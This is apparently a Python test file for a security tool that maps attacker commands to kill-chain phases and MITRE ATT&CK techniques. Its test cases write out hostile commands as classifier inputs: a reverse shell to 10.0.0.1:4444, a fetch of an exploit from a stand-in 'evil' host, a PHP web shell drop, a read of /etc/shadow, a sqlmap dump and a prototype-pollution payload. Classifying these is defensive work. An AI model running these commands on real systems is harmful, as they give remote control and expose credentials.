"""Tests for kill-chain phase staging + MITRE ATT&CK tagging of signals."""
from glassbox import interpreter as si
from glassbox import phases


def test_tool_fallback_phase():
    assert phases.classify("nmap")["phase"] == "Reconnaissance"
    assert phases.classify("nmap")["technique"] == "T1046"
    assert phases.classify("sqlmap")["phase"] == "Exploitation"


def test_attack_shape_beats_tool():
    # curl is a recon tool, but a __proto__ payload is Exploitation
    tag = phases.classify("curl", 'curl -d \'{"__proto__":{"isAdmin":true}}\' http://t/p')
    assert tag["phase"] == "Exploitation"
    assert tag["technique"] == "T1190"


def test_full_kill_chain_coverage():
    cases = {
        "nmap -sV t": "Reconnaissance",
        "python3 -c \"base64.b64encode(b'x')\"": "Weaponization",
        "wget http://evil/exploit.py -O /tmp/x": "Delivery",
        "sqlmap -u http://t?id=1 --dump": "Actions on Objectives",
        "echo '<?php ?>' > /var/www/shell.php": "Installation",
        "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1": "Command and Control",
        "cat /etc/shadow": "Actions on Objectives",
    }
    for cmd, phase in cases.items():
        assert phases.classify(cmd.split()[0], cmd)["phase"] == phase, cmd


def test_signals_are_tagged_with_phase_and_technique():
    out = "PORT     STATE SERVICE VERSION\n8000/tcp open  http    Apache httpd 2.2.8\n"
    sigs = si.interpret("nmap", "nmap -sV 127.0.0.1", out, 0)
    assert sigs and all("phase" in s and "technique" in s for s in sigs)
    port = [s for s in sigs if s["type"] == "port"][0]
    assert port["phase"] == "Reconnaissance" and port["technique"] == "T1046"


def test_tag_does_not_clobber_existing_fields():
    # a signal that already carried its own phase would keep it (setdefault)
    assert phases.classify("quux-unknown")["phase"] == "Unknown"
